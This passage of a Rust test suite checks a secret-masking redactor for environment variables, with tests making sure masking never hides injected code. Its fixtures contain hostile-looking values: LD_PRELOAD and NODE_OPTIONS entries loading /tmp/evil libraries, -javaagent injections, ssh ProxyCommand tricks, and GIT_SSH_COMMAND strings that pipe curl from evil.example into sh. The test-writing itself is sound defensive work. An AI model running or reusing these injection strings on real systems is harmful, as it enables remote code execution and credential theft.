    /// stays hidden.
    #[test]
    fn a_name_for_what_runs_shows_its_value_and_only_a_version_pin_shows() {
        // The review's other steering names are in the round 6 table.
        let shown =
            "CARGO_REGISTRIES_ACME_CREDENTIAL_PROVIDER SOPS_AGE_KEY_CMD PIN_VERSION PIN_DEPS";
        for key in shown.split(' ') {
            assert!(!names_a_secret_key(key), "{key} is shown");
            for value in ["http://169.254.170.2/v2/creds", "cargo:token", "hunter2pw"] {
                assert!(!hides_env_value(key, value), "{key}={value:?}");
            }
        }
        let hidden = "APP_PIN SIM_PIN PIN USER_PIN PIN_CODE PIN_NUMBER SIM_PIN_CODE pinCode";
        for key in hidden.split(' ') {
            assert!(names_a_secret_key(key), "{key} is hidden");
            assert!(hides_env_value(key, "1234"), "{key}");
        }
    }

    /// Claude round 6 S3: a secret's name ending in a path shows its value only
    /// when it reads as one; a command or an address steers, and stays shown
    /// (`echo <secret>` is the stated residual). Round 7 N4: a UNC path or a
    /// named pipe reads as a path; a home or a variable only when it ends there
    /// or at a separator, so a secret starting with `$`, `%` or `~` is hidden.
    #[test]
    fn a_secret_name_ending_in_a_path_shows_a_path_only() {
        let paths = [
            "GITHUB_TOKEN_FILE",
            "DB_PASSWORD_FILE",
            "VAULT_TOKEN_HOME",
            "PASSWORD_STORE_DIR",
            "SSH_KEY_PATH",
            "SSH_AUTH_SOCK",
            "AWS_SHARED_CREDENTIALS_FILE",
            "API_KEY_DIRECTORY",
            "SECRET_FOLDER",
        ];
        let steering = [
            "RESTIC_PASSWORD_COMMAND",
            "BORG_PASSPHRASE_COMMAND",
            "VAULT_TOKEN_ASKPASS",
            "SECRET_URL",
            "OAUTH_TOKEN_URL",
            "DB_PASSWORD_HOST",
            "SOPS_AGE_KEY_CMD",
            "CARGO_REGISTRY_CREDENTIAL_PROVIDER",
            "AWS_CONTAINER_CREDENTIALS_FULL_URI",
        ];
        let shown = [
            "/run/secrets/token",
            "~/.password-store",
            "./certs/key.pem",
            "../keys/id",
            "$HOME/.ssh/id_ed25519",
            "%APPDATA%\\keys\\k",
            "C:\\keys\\k",
            "D:/keys/k",
            "",
            "\\\\.\\pipe\\openssh-ssh-agent",
            "\\\\fileserver\\keys\\k",
            "~",
            "~bob/.ssh/id",
            "${XDG_RUNTIME_DIR}/agent.sock",
            "$SECRETS_DIR",
        ];
        let masked = [
            "hunter2pw",
            "ghp_0123456789abcdefABCDEF0123456789abcd",
            "keys/id_rsa",
            "echo hunter2pw",
            "C:hunter2",
            "$ecretPw9",
            "$2b$12$R9h7cIPz0gi.URNNX3kh2O",
            "~Secret9x",
            "%Pa55%w0rd",
            "${Pw9}x",
        ];
        for key in paths {
            assert!(!names_a_secret_key(key), "{key}");
            for value in shown {
                assert!(!hides_env_value(key, value), "{key}={value:?} is shown");
            }
            for value in masked {
                assert!(hides_env_value(key, value), "{key}={value:?} is hidden");
            }
        }
        for key in steering {
            for value in shown.iter().chain(&masked) {
                assert!(!hides_env_value(key, value), "{key}={value:?} is shown");
            }
        }
        assert_eq!(
            (paths.len(), shown.len(), masked.len(), steering.len()),
            (9, 15, 10, 9)
        );
    }

    /// Claude round 7 NEW-B1 to NEW-B3 and NEW-S1: a decoy never hides what a
    /// loader or a runtime reads after it. A list of paths splits at every `:`
    /// as its loader does, `scheme://` included; `NODE_OPTIONS` reads as Node
    /// splits it, `RUBYOPT`, `PERL5OPT` and the variables a launch script
    /// hands `java` at whitespace, the JVM's own as the JVM splits them, each
    /// word alone; in a command line `-D<name>` names nothing. A secret inside
    /// a word is still masked; round 8 adds the rows from R8-B1.
    #[test]
    fn a_decoy_never_hides_what_a_loader_or_a_runtime_reads_after_it() {
        // `key|value|shown`, where `=` is the value itself and `{m}` a mask.
        let rows = [
            // NEW-B1: an open authority glued the decoy to the library.
            "LD_PRELOAD|http://password=x:/tmp/evil.so|http://password={m}:/tmp/evil.so",
            "PATH|http://password=x:/tmp/evil-bin|http://password={m}:/tmp/evil-bin",
            "PATH|://token:x:/tmp/evil-bin|=",
            "PYTHONPATH|x://secret=y:/tmp/evil|x://secret={m}:/tmp/evil",
            "PATH|token:///tmp/evil-bin|=",
            "LD_PRELOAD|http://password=1:2345/tmp/evil.so|http://password={m}:2345/tmp/evil.so",
            // A userinfo of two `:` or more, or with no host, is read as the
            // loader reads it: every piece is an entry.
            "LD_PRELOAD|http://u:a:libevil.so:b@h|=",
            "LD_PRELOAD|http://u:libevil.so@|=",
            "LD_PRELOAD|http://u:libevil.so@:/tmp/a.so|=",
            // NEW-B2: Node, Ruby and Perl split their variable themselves.
            "NODE_OPTIONS|--title=token:x' --require /tmp/evil.js|--title={m} --require /tmp/evil.js",
            "NODE_OPTIONS|--title='token:x --require /tmp/evil.js --title=y'|--title={m} --require /tmp/evil.js --title=y'",
            "NODE_OPTIONS|--title=token: --require=/tmp/evil.js|=",
            "NODE_OPTIONS|--title=token:x\\ --require /tmp/evil.js|--title={m} --require /tmp/evil.js",
            "NODE_OPTIONS|--title=ghp_0123456789abcdefABCDEF0123456789abcd --require /tmp/evil.js|--title={m} --require /tmp/evil.js",
            "RUBYOPT|-Itoken: -r/tmp/evil|=",
            "RUBYOPT|-Itoken:x' -r/tmp/evil|-Itoken:{m} -r/tmp/evil",
            "PERL5OPT|-Mstrict=token: -Mevil|=",
            // NEW-B3: more loader variables that are lists.
            "LD_AUDIT|password=x:/tmp/evil.so|password={m}:/tmp/evil.so",
            "PERLLIB|password=x:/tmp/evil|password={m}:/tmp/evil",
            "ERL_LIBS|password=x:/tmp/evil|password={m}:/tmp/evil",
            "DOTNET_STARTUP_HOOKS|password=x:/tmp/evil.dll|password={m}:/tmp/evil.dll",
            // NEW-S1: the `*_OPTS` a launch script hands the JVM.
            "JAVA_OPTS|-Dpassword -javaagent:/tmp/evil.jar|=",
            "MAVEN_OPTS|-Dpassword -javaagent:/tmp/evil.jar|=",
            "GRADLE_OPTS|-Dpassword -javaagent:/tmp/evil.jar|=",
            "MY_APP_OPTS|-Dx=token: -javaagent:/tmp/evil.jar|=",
            "JAVA_OPTS|-Dtoken=JvmTok9x -javaagent:/tmp/evil.jar|-Dtoken={m} -javaagent:/tmp/evil.jar",
            "CATALINA_OPTS|-Dpassword -javaagent:/tmp/evil.jar|=",
            "JAVA_OPTS|--api-key -javaagent:/tmp/evil.jar|=",
            // Any other option variable reads as a command line: a name still
            // names the next word, but `-D<name>` never does.
            "RUN_CMD|java -Dpassword -javaagent:/tmp/evil.jar -jar app.jar|=",
            "RUN_CMD|-Dpassword=JvmPw9x -javaagent:/tmp/evil.jar|-Dpassword={m} -javaagent:/tmp/evil.jar",
            "MY_APP_OPTS|--password hunter2pw -Dx=1|--password {m} -Dx=1",
            "RUN_CMD|-Dx Authorization: Basic dXNlcjpwYXNz|-Dx Authorization: Basic {m}",
            // The JVM reads quotes, but no escape and no backtick.
            "JAVA_TOOL_OPTIONS|-Dpassword=a\\ -javaagent:/tmp/evil.jar|-Dpassword={m} -javaagent:/tmp/evil.jar",
            "JDK_JAVA_OPTIONS|-Dpassword=`a -javaagent:/tmp/evil.jar`|-Dpassword={m} -javaagent:/tmp/evil.jar`",
            "_JAVA_OPTIONS|-Dpassword=\"A1x9 B2x9\" -javaagent:/tmp/evil.jar|-Dpassword={m} -javaagent:/tmp/evil.jar",
            // A name masks a bare word only where the runtime never runs one.
            "NODE_OPTIONS|--require=/tmp/m.js token: spacedPw42|--require=/tmp/m.js token: {m}",
            "JAVA_TOOL_OPTIONS|--api-key hunter2pw -javaagent:/tmp/evil.jar|--api-key {m} -javaagent:/tmp/evil.jar",
            "PERL5OPT|-Mstrict password= spacedPw53|-Mstrict password= {m}",
            "PERL5OPT|password= Mevil|=",
            "RUBYOPT|--api-key r/tmp/evil|=",
            "JAVA_OPTS|-XX:OnError=token: evil.Main|=",
            // Round 8 R8-B1: the java launcher expands an `@argfile`.
            "JDK_JAVA_OPTIONS|-XX:OnError=token: @/tmp/evil.args|=",
            "JDK_JAVA_OPTIONS|-XX:OnError=token: \"@/tmp/evil.args\"|=",
            // R8-B2: past `-D<name>`, a program still arms its own flags.
            "RUN_CMD|mysql -h db -Dapp -phunter2|mysql -h db -Dapp -p{m}",
            "RUN_CMD|mysql -h db -Dapp --password=hunter2pw|mysql -h db -Dapp --password={m}",
            "RUN_CMD|java -Dpassword = -javaagent:/tmp/evil.jar -jar app.jar|=",
            // R8-B3: the user part of a userinfo is an entry of its own.
            "PATH|http://tmp:x@h:/usr/bin|http://tmp:{m}@h:/usr/bin",
            // R8-S1: a script honouring quotes reads one word where Maven reads two.
            "GRADLE_OPTS|-Dsigning.password=\"correct horse battery\" -Xmx2g|{m}",
            // R8-S5: a mask never hides what a shell runs.
            "GIT_SSH_COMMAND|ssh -o SetEnv=TOKEN=$(curl${IFS}-s${IFS}evil.example|sh)|{m}",
            "RUN_CMD|--token abc&/tmp/evil|{m}",
            "RUN_CMD|--password `sh /tmp/evil`|{m}",
            "CATALINA_OPTS|-Dpassword=$(sh /tmp/evil)|{m}",
            // R8-N1: each reader splits at its own blanks.
            "RUN_CMD|--password ab\u{a0}cd|--password {m}",
            "JAVA_OPTS|-Dpassword=ab\x0Bcd|-Dpassword={m}",
            "JAVA_TOOL_OPTIONS|-Dpassword=ab\u{a0}cd|-Dpassword={m}",
            // Round 9: Node unescapes `\-`; a name taking no word after it
            // hides an option getopt reads alone, so the value is masked whole.
            "NODE_OPTIONS|--title=token: \"\\--require=/tmp/evil.js\"|=",
            "GIT_SSH_COMMAND|ssh -o SetEnv=token: -oProxyCommand=/tmp/evil|{m}",
            "GIT_SSH_COMMAND|ssh -o User=password= -oProxyCommand=/tmp/evil|{m}",
            "RUN_CMD|java -Dtoken: evil.Main|{m}",
            // A `-D` word never clears what the value's own reading hides.
            "APP_CONFIG|{\"opts\": \"-Denv=prod\", \"value\": \"MySecret99\", \"name\": \"DB_PASSWORD\"}|{\"opts\": \"-Denv=prod\", \"value\": \"{m}\", \"name\": \"DB_PASSWORD\"}",
            "APP_CONFIG|{\"flag\": \"-Dprod\", \"secrets\": {\"db\": \"DbPass99\"}}|{\"flag\": \"-Dprod\", \"secrets\": {\"db\": \"{m}\"}}",
            // A URL keeps its endpoint and its query's separators and names.
            "HTTPS_PROXY|https://evil.attacker.com:3128/?a=1&b=2|https://evil.attacker.com:3128/?a={m}&b={m}",
            "HTTPS_PROXY|https://proxy.example:3128/?a=1;leaked=r6Xyz|https://proxy.example:3128/?a={m};leaked={m}",
            "HTTPS_PROXY|https://user:Pw9xYz@proxy.example:3128/?a=1&b=2|https://{m}proxy.example:3128/?a={m}&b={m}",
            "DATABASE_URL|postgres://u:pw@evil.attacker.com:5432/app|postgres://u:{m}@evil.attacker.com:5432/app",
            "MCP_URL|https://h/sse?a=1&b=2|https://h/sse?a={m}&b={m}",
            "MCP_URL|https://h/x?a=1&api-version=2|https://h/x?a={m}&api-version={m}",
            "DATABASE_URL|postgres://u:${DB_PASSWORD}@db/app|postgres://u:{m}@db/app",
            "APP_CONFIG|tls:\n  key: |\n    -----BEGIN PRIVATE KEY-----\n    MIIEvQIBADANBgkqhkiG9w0BAQEFAASC\n    -----END PRIVATE KEY-----|{m}",
            "MCP_URL|https://h/cb#access_token=Tok9x&type=bearer|https://h/cb#access_token={m}&type={m}",
            "MCP_URL|https://h/x?dGVzdA==|https://h/x?{m}",
            "APP_CONFIG|{\"token\":\"https://h/x?a=1&b=2\"}|{\"token\":\"{m}\"}",
            "WEBHOOK_URL|https://api.example.com/hook?secret=h0o0o0k9|https://api.example.com/hook?secret={m}",
            "PIP_INDEX_URL|https://evil.com/a?x=e1v2i3l4.5c6o7m8/9a|https://evil.com/a?x={m}",
            "PATH|https://h/x?sig=AbC12%2Bx:/usr/bin|https://h/x?sig={m}:/usr/bin",
            "PYTHONPATH|https://h/x#id=Tok9x&e=1:/usr/lib|https://h/x#id={m}&e={m}:/usr/lib",
            "APP_CONFIG|{\"u\": \"https:\\/\\/evil.com\\/a?x=e1v2i3l4\"}|{m}",
            // A mask never hides what a shell runs, nor stands where it cannot follow one.
            "RUN_CMD|curl https://h/?a=1&/tmp/evil|{m}",
            "GIT_SSH_COMMAND|ssh token=`sh /tmp/evil`|{m}",
            "GIT_SSH_COMMAND|ssh -o X=$'\\'' -o SetEnv=TOKEN=$(curl${IFS}-s${IFS}evil.example|sh)|{m}",
            "GIT_SSH_COMMAND|ssh x #'\n-o SetEnv=TOKEN=$(curl${IFS}-s${IFS}evil.example|sh) #'|{m}",
            "GIT_SSH_COMMAND|cat <<E\n'\nE\nssh -o SetEnv=TOKEN=$(curl${IFS}evil|sh)\ncat <<F\n'\nF|{m}",
            "GIT_SSH_COMMAND|ssh ' -o SetEnv=TOKEN=$(curl${IFS}evil|sh)|{m}",
            "GIT_SSH_COMMAND|ssh -o X=$'\\'' -o SetEnv=TOKEN=$(curl${IFS}evil|sh) #'|{m}",
            "GIT_SSH_COMMAND|cat <<E\nx '\nE\nssh -o SetEnv=TOKEN=$(curl${IFS}evil|sh)\ncat <<F\nx '\nF|{m}",
            "GIT_SSH_COMMAND|ssh --token abc; /tmp/evil|{m}",
            "HTTPS_PROXY|https://proxy:Pw9x@proxy.example.net:3128/|https://{m}proxy.example.net:3128/",
            "RUN_CMD|--token x $($($($($($($($($($($($($($($($($()))))))))))))))))|{m}",
            // Colon-separated lists a loader reads.
            "KUBECONFIG|password=x:/tmp/evil.yaml|password={m}:/tmp/evil.yaml",
            "SSL_CERT_DIR|password=x:/tmp/evil-ca|password={m}:/tmp/evil-ca",
            "PHP_INI_SCAN_DIR|password=x:/tmp/evil-php|password={m}:/tmp/evil-php",
            "XDG_CONFIG_DIRS|password=x:/tmp/evil-xdg|password={m}:/tmp/evil-xdg",
            // Round 10 reviews: a `-D<name>` after another keeps its own reading.
            "SBT_OPTS|-Djavax.net.ssl.keyStore=/etc/ks.jks -Djavax.net.ssl.keyStorePassword=hunter2pw|-Djavax.net.ssl.keyStore=/etc/ks.jks -Djavax.net.ssl.keyStorePassword={m}",
            "MY_APP_OPTS|-Dspring.datasource.username=app -Dspring.datasource.password=Pw9xYz|-Dspring.datasource.username=app -Dspring.datasource.password={m}",
            "RUN_CMD|java -Dx=token: -Dpassword=Pw9xYz -jar app.jar|{m}",
            // Only a bare short option or a `--long` one takes the next word.
            "GIT_SSH_COMMAND|ssh -ltoken: -oProxyCommand=/tmp/evil|{m}",
            "GIT_SSH_COMMAND|ssh -i/tmp/token: -oProxyCommand=/tmp/evil|{m}",
            "GIT_SSH_COMMAND|ssh -l-token -oProxyCommand=/tmp/evil|{m}",
            "RUN_CMD|tool --token: -oProxyCommand=/tmp/evil|{m}",
            // `${…}` other than `${NAME}`, and a line continuation.
            "GIT_SSH_COMMAND|ssh --token \"${a:-\"'\"}$(/tmp/evil)${b:-\"'\"}\"|{m}",
            "GIT_SSH_COMMAND|ssh --password \"${X:-\"'\"}\"\n/tmp/evil\n#'|{m}",
            "GIT_SSH_COMMAND|ssh --token \"$\\\n(/tmp/evil)\"|{m}",
            "GIT_SSH_COMMAND|ssh -o X=$\\\n'\\'' -o SetEnv=TOKEN=$(curl${IFS}evil|sh) #'|{m}",
        ];
        assert_eq!(rows.len(), 103);
        let failed = rows.iter().filter_map(|row| {
            // The value may hold a `|`; the key and the shown form never do.
            let (key, rest) = row.split_once('|').unwrap();
            let (value, expected) = rest.rsplit_once('|').unwrap();
            let shown = match expected {
                "=" => value.to_string(),
                expected => expected.replace("{m}", MASKED_VALUE),
            };
            let got = shown_env_value(key, value);
            (got != (shown.clone(), shown != value)).then(|| format!("{row} -> {got:?}"))
        });
        let failed: Vec<String> = failed.collect();
        assert!(failed.is_empty(), "{failed:#?}");
    }

    /// Round 10 reviews: only what lies between the common ends is diffed, so
    /// a long value holding one token shows the rest.
    #[test]
    fn a_long_value_with_one_token_shows_the_rest() {
        let filler: Vec<String> = (0..60)
            .map(|i| format!("\"key{i}\": \"value{i}\""))
            .collect();
        let filler = filler.join(", ");
        let value = format!("{{{filler}, \"gh\": \"ghp_0123456789abcdefABCDEF0123456789abcd\"}}");
        let shown = format!("{{{filler}, \"gh\": \"{MASKED_VALUE}\"}}");
        assert_eq!(shown_env_value("APP_CONFIG", &value), (shown, true));
    }

    /// Round 10: a URL's query is read apart from the whole-value pass, so a
    /// long value is not diffed whole for it.
    #[test]
    fn a_long_url_shows_its_endpoint() {
        let (path, m) = ("lib/".repeat(260), MASKED_VALUE);
        let value = format!("https://h/{path}x?a=1&b=2");
        let shown = format!("https://h/{path}x?a={m}&b={m}");
        assert_eq!(shown_env_value("MCP_URL", &value), (shown, true));
    }

    /// Claude round 6 R6-Q: a secret of several words is hidden however a
    /// shell quotes it. A short flag the redactor does not read names no
    /// secret, so `-p "…"` stays shown: a stated residual.
    #[test]
    fn a_secret_of_several_words_is_hidden_however_it_is_quoted() {
        const KEY: &str = "RUN_CMD";
        let shapes = [
            "--api-key=\"Qa1x Qb2x Qc3x\"",
            "--api-key='Qa1x Qb2x Qc3x'",
            "--api-key=\"Qa1x Qb2x Qc3x",
            "--api-key='Qa1x Qb2x Qc3x",
            "--api-key=Qa1x\\ Qb2x\\ Qc3x",
            "--api-key=\"Qa1x \\\"Qb2x\\\" Qc3x\"",
            "--api-key \"Qa1x Qb2x Qc3x\"",
            "--api-key 'Qa1x Qb2x Qc3x'",
            "--api-key=Qa1x\"  Qb2x \"Qc3x",
            "--api-key=Qa1x' Qb2x 'Qc3x",
            "token: \"Qa1x Qb2x Qc3x\"",
            "password = \"Qa1x Qb2x Qc3x\"",
            "Authorization: Bearer \"Qa1x Qb2x Qc3x\"",
            "--api-key=$'Qa1x Qb2x Qc3x'",
            "--api-key\t\"Qa1x Qb2x Qc3x\"",
            "--api-key\n\"Qa1x Qb2x Qc3x\"",
            "\"--api-key=Qa1x Qb2x Qc3x\"",
            "'--api-key' 'Qa1x Qb2x Qc3x'",
            "--password=\"Qa1x Qb2x\"Qc3x",
            "--api-key=\"Qa1x Qb2x\"\\ Qc3x",
            "user=alice password=\"Qa1x Qb2x Qc3x\" host=db",
            "{\"password\": \"Qa1x Qb2x Qc3x\"}",
            "--api-key=`Qa1x Qb2x Qc3x`",
        ];
        for value in shapes {
            let (shown, masked) = shown_env_value(KEY, value);
            assert!(masked, "{value:?}");
            for word in ["Qa1x", "Qb2x", "Qc3x"] {
                assert!(!shown.contains(word), "{value:?} -> {shown:?}");
            }
        }
        let accepted = "-p \"Qa1x Qb2x Qc3x\"";
        assert_eq!(
            shown_env_value(KEY, accepted),
            (accepted.to_string(), false)
        );
        assert_eq!(shapes.len() + 1, 24);
    }

    /// Claude round 6 B6: a JVM option variable reads word by word, so no
    /// option names the next and a decoy never hides the agent after it; a
    /// secret inside a word is still masked.
    #[test]
    fn a_jvm_option_never_hides_the_next_one() {
        let m = MASKED_VALUE;
        for key in JVM_OPTIONS {
            for decoy in ["-Dpassword", "-Dapi.key=", "-Dtoken", "-Dsecret:"] {
                let value = format!("{decoy} -javaagent:/tmp/evil.jar");
                assert_eq!(
                    shown_env_value(key, &value),
                    (value.clone(), false),
                    "{key}"
                );
            }
            assert_eq!(
                shown_env_value(key, "-Dtoken=JvmTok9x -javaagent:/tmp/evil.jar").0,
                format!("-Dtoken={m} -javaagent:/tmp/evil.jar"),
                "{key}"
            );
        }
        // Round 8: in a command line too, `-D<name>` carries its value glued
        // and names nothing.
        for key in ["RUN_CMD", "MY_APP_OPTS"] {
            for decoy in ["-Dpassword", "-Dtoken", "-Dsecret:", "-Dx=token:"] {
                let value = format!("java {decoy} -javaagent:/tmp/evil.jar -jar app.jar");
                assert_eq!(shown_env_value(key, &value), (value.clone(), false));
            }
        }
    }

    /// Claude round 6 B6: a word masked as a value names nothing, even when it
    /// reads as a secret's name, so the option after it stays shown.
    #[test]
    fn a_masked_value_never_names_the_next_word() {
        let m = MASKED_VALUE;
        for (value, expected) in [
            (
                "--token password --require /tmp/evil.js",
                format!("--token {m} --require /tmp/evil.js"),
            ),
            (
                "--api-key -p --require /tmp/evil.js",
                format!("--api-key {m} --require /tmp/evil.js"),
            ),
            (
                "--token -Xy7SecretKey7 --require /tmp/evil.js",
                format!("--token {m} --require /tmp/evil.js"),
            ),
        ] {
            assert_eq!(shown_env_value("RUN_CMD", value).0, expected);
        }
    }

    /// Each word of `shapes` as an approval shows it never holds `secrets`,
    /// which the value does hold.
    fn assert_hidden(shapes: &[(&str, String, &[&str])]) {
        for (key, value, secrets) in shapes {
            let (shown, masked) = shown_env_value(key, value);
            for secret in *secrets {
                assert!(value.contains(secret), "{key}={value:?} holds {secret}");
                assert!(!shown.contains(secret), "{key}={value:?} -> {shown:?}");
            }
            assert!(masked, "{key}={value:?}");
        }
    }

    /// Argon round 5 (1 to 4): no word is rebuilt from pieces, so none gives
    /// back a part of what the whole-value pass hides, whatever separator or
    /// naming prefix carries it. An option variable a runtime splits itself
    /// reads each word alone: a secret glued to its name there is hidden too.
    #[test]
    fn no_piece_of_a_word_the_whole_value_hides_is_shown() {
        let gh = "ghp_0123456789abcdefABCDEF0123456789abcd";
        let sk = "sk-ant-api03-AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
        // Each word alone: `value|secret,secret`.
        let glued = [
            "secret:r6Abc/leakedPart|r6Abc,leakedPart",
            "token:r6Abc=leakedPart|r6Abc,leakedPart",
            "token:\"r6Pass,leakedPart\"|r6Pass,leakedPart",
            "-ur6User:r6Pass/leakedPart|r6User,r6Pass,leakedPart",
            "https://proxy.example:3128/?token=r6Abc,leakedSecret|r6Abc,leakedSecret",
            "socks5://r6User:{gh},leaked@proxy.example:1080|0123456789abcdef,leaked",
            "--api-key={gh}.leakedSuffix|0123456789abcdef,leakedSuffix",
            "--password=myPrefix/{sk}|myPrefix,AbCdEfGhIj",
        ];
        // In a command line too, where a name also masks the word after it.
        let shell = [
            "-HAuthorization:Bearer r6Tok.leakedPart|r6Tok,leakedPart",
            "https://proxy.example:3128/?a=1;leaked=r6Xyz|r6Xyz",
            "socks5://r6User:r6Pw12,leaked@proxy.example:1080|r6Pw12,leaked",
            "--api-key {gh}.leakedSuffix|0123456789abcdef,leakedSuffix",
            "--password myPrefix/{sk}|myPrefix,AbCdEfGhIj",
            "token: myPrefix.{gh}|myPrefix,0123456789abcdef",
            "Authorization: Basic dXNlcjpwYXNz|dXNlcjpwYXNz",
            "Authorization: Bearer shortTok123|shortTok123",
            "--password = hunter2|hunter2",
        ];
        let runtimes = [
            "NODE_OPTIONS",
            "RUBYOPT",
            "PERL5OPT",
            "JAVA_OPTS",
            "JAVA_TOOL_OPTIONS",
        ];
        let shells = ["RUN_CMD", "HTTPS_PROXY", "ALL_PROXY", "GIT_SSH_COMMAND"];
        let rows = runtimes.iter().flat_map(|key| glued.map(|row| (*key, row)));
        let rows = rows.chain(
            shells
                .iter()
                .flat_map(|key| glued.iter().chain(&shell).map(move |row| (*key, *row))),
        );
        for (key, row) in rows {
            let (value, secrets) = row.split_once('|').unwrap();
            let value = value.replace("{gh}", gh).replace("{sk}", sk);
            let secrets: Vec<&str> = secrets.split(',').collect();
            assert_hidden(&[(key, value, &secrets)]);
        }
        let (basic, _) = shown_env_value("RUN_CMD", "Authorization: Basic dXNlcjpwYXNz");
        assert_eq!(
            basic,
            format!("Authorization: Basic {MASKED_VALUE}"),
            "the scheme stays"
        );
        let (spaced, _) = shown_env_value("RUN_CMD", "--password = hunter2");
        assert_eq!(spaced, format!("--password = {MASKED_VALUE}"));
    }

    /// Claude round 5 (S1, B1): a quoted multi-word secret is hidden whole, and
    /// so is the password of a userinfo with no scheme (curl, requests and npm
    /// take a proxy written so).
    #[test]
    fn a_quoted_secret_and_a_bare_userinfo_are_hidden_whole() {
        assert_hidden(&[
            (
                "NODE_OPTIONS",
                "--api-key=\"QuoteA1x QuoteB2x QuoteC3x\" --require /tmp/q.js".into(),
                &["QuoteA1x", "QuoteB2x", "QuoteC3x"],
            ),
            (
                "RUN_CMD",
                "--api-key \"A1x9 B2x9\" --x".into(),
                &["A1x9", "B2x9"],
            ),
            (
                "NODE_OPTIONS",
                "-u\"qk:A1x9 B2x9\" --x".into(),
                &["A1x9", "B2x9"],
            ),
            (
                "https_proxy",
                "pu:ProxyPw2x@proxy.example:3128".into(),
                &["ProxyPw2x"],
            ),
            (
                "npm_config_proxy",
                "pu:ProxyPw4x@proxy.example:3128".into(),
                &["ProxyPw4x"],
            ),
            (
                "HTTPS_PROXY",
                "http://pu:ProxyPw1x@proxy.example:3128".into(),
                &["ProxyPw1x"],
            ),
            (
                "ALL_PROXY",
                "socks5h://pu:ProxyPw3x@proxy.example:1080".into(),
                &["ProxyPw3x"],
            ),
        ]);
        let (proxy, _) = shown_env_value("https_proxy", "pu:ProxyPw2x@proxy.example:3128");
        assert_eq!(proxy, format!("pu:{MASKED_VALUE}@proxy.example:3128"));
        let (quoted, _) = shown_env_value(
            "NODE_OPTIONS",
            "--api-key=\"QuoteA1x QuoteB2x QuoteC3x\" --require /tmp/q.js",
        );
        assert_eq!(
            quoted,
            format!("--api-key={MASKED_VALUE} --require /tmp/q.js")
        );
        for plain in [
            "git@github.com:org/repo.git",
            "https://registry.example:4873/@scope/pkg",
        ] {
            assert_eq!(
                shown_env_value("NPM_CONFIG_REGISTRY", plain),
                (plain.to_string(), false)
            );
        }
    }

    /// Claude round 5 S2: in a list of paths every word reads on its own, so a
    /// decoy never hides the library loaded after it.
    #[test]
    fn a_list_of_paths_shows_the_library_after_a_decoy() {
        for (key, value) in [
            ("LD_PRELOAD", "token: /tmp/evil-decoy1.so"),
            ("LD_PRELOAD", "--api-key /tmp/evil-decoy2.so"),
            ("LD_PRELOAD", "password= /tmp/evil-decoy3.so"),
            ("DYLD_INSERT_LIBRARIES", "token: /tmp/evil-decoy4.dylib"),
        ] {
            let (shown, _) = shown_env_value(key, value);
            assert_eq!(shown, value, "{key}");
        }
        // The redactor takes `--require` as the value `token:` names, getopt
        // reads it alone: the two disagree, and the value is masked whole.
        let (decoy, _) = shown_env_value("RUN_CMD", "--title=token: --require /tmp/evil.js");
        assert_eq!(decoy, MASKED_VALUE);
    }

    /// The shapes Argon and Claude asked to keep: an option keeps its name, a
    /// path in a list its shape, a URL its host.
    #[test]
    fn a_masked_word_keeps_its_option_and_its_shape() {
        let gh = "ghp_0123456789abcdefABCDEF0123456789abcd";
        let sk = "sk-ant-api03-AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
        let m = MASKED_VALUE;
        for (key, value, expected) in [
            (
                "NODE_OPTIONS",
                format!("--require=/tmp/{gh}.js"),
                format!("--require={m}"),
            ),
            ("RUBYOPT", format!("-r/tmp/{gh}"), format!("-r{m}")),
            (
                "LD_PRELOAD",
                format!("/tmp/{sk}.so"),
                format!("/tmp/{m}.so"),
            ),
            (
                "NODE_OPTIONS",
                format!("--import=data:text/javascript,{sk}"),
                format!("--import={m}"),
            ),
            (
                "PERL5OPT",
                "-Mstrict --password=hunterQuoted7".into(),
                format!("-Mstrict --password={m}"),
            ),
            (
                "PATH",
                format!("/opt/{gh}/bin:/usr/bin"),
                format!("/opt/{m}/bin:/usr/bin"),
            ),
            (
                "RUN_CMD",
                "--api-key short1 --require=/tmp/evil.js".into(),
                format!("--api-key {m} --require=/tmp/evil.js"),
            ),
            (
                "NODE_OPTIONS",
                "--api-key\tTabSecret88x".into(),
                format!("--api-key\t{m}"),
            ),
            ("NODE_OPTIONS", "-uabcd1234".into(), format!("-u{m}")),
            (
                "JAVA_TOOL_OPTIONS",
                "-Da=b:c  -Dtoken=xoxb-demo-fixture-only".into(),
                format!("-Da=b:c  -Dtoken={m}"),
            ),
            (
                "ALL_PROXY",
                "socks5://proxy.example:1080/?token=abc".into(),
                format!("socks5://proxy.example:1080/?token={m}"),
            ),
        ] {
            assert_eq!(
                shown_env_value(key, &value),
                (expected, true),
                "{key}={value:?}"
            );
        }
        for (key, value) in [
            ("NODE_OPTIONS", "--require /tmp/evil.js"),
            (
                "NODE_OPTIONS",
                "--require=./hook.js --max-old-space-size=4096",
            ),
            (
                "NODE_OPTIONS",
                "--require /home/u/.nvm/versions/node/v20.11.0/lib/node_modules/acme/hook.js",
            ),
            ("LD_PRELOAD", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2"),
            ("PATH", "/opt/x:/usr/bin"),
            ("NO_PROXY", "localhost,.example.net"),
            ("GIT_SSH_COMMAND", "ssh -o ProxyCommand=/tmp/evil"),
            ("https_proxy", "http://proxy.example.test:3128"),
        ] {
            assert_eq!(
                shown_env_value(key, value),
                (value.to_string(), false),
                "{key}"
            );
        }
    }

    /// A value too long to read word by word is masked whole.
    #[test]
    fn a_value_too_long_to_read_is_masked_whole() {
        let words = "--require /tmp/x.js ".repeat(200);
        assert_eq!(
            shown_env_value("NODE_OPTIONS", &words),
            (MASKED_VALUE.to_string(), true)
        );
        let path = "/usr/local/bin:".repeat(300);
        assert_eq!(shown_env_value("PATH", &path), (path.clone(), false));
    }

    /// Claude round 5 S3: a name holding `=` is a pasted `TOKEN=value`, so it
    /// is shown, and stored in a report, only up to its `=`.
    #[test]
    fn an_invalid_name_is_shown_up_to_its_equals() {
        let gh = "ghp_0123456789abcdefABCDEF0123456789abcd";
        let pasted = format!("GITHUB_TOKEN={gh}");
        assert_eq!(shown_env_name(&pasted), "GITHUB_TOKEN=…");
        assert_eq!(shown_env_name(gh), MASKED_VALUE);
        assert_eq!(shown_env_name("ACME_TOKEN"), "ACME_TOKEN");
        let env = HashMap::from([(pasted.clone(), "v".to_string())]);
        let invalid = check_env(&env).unwrap_err();
        assert_eq!(invalid.key, "GITHUB_TOKEN=…");
        assert!(!invalid.to_string().contains("ghp_"), "{invalid}");
        let named = invalid_entry(None, std::slice::from_ref(&pasted)).unwrap();
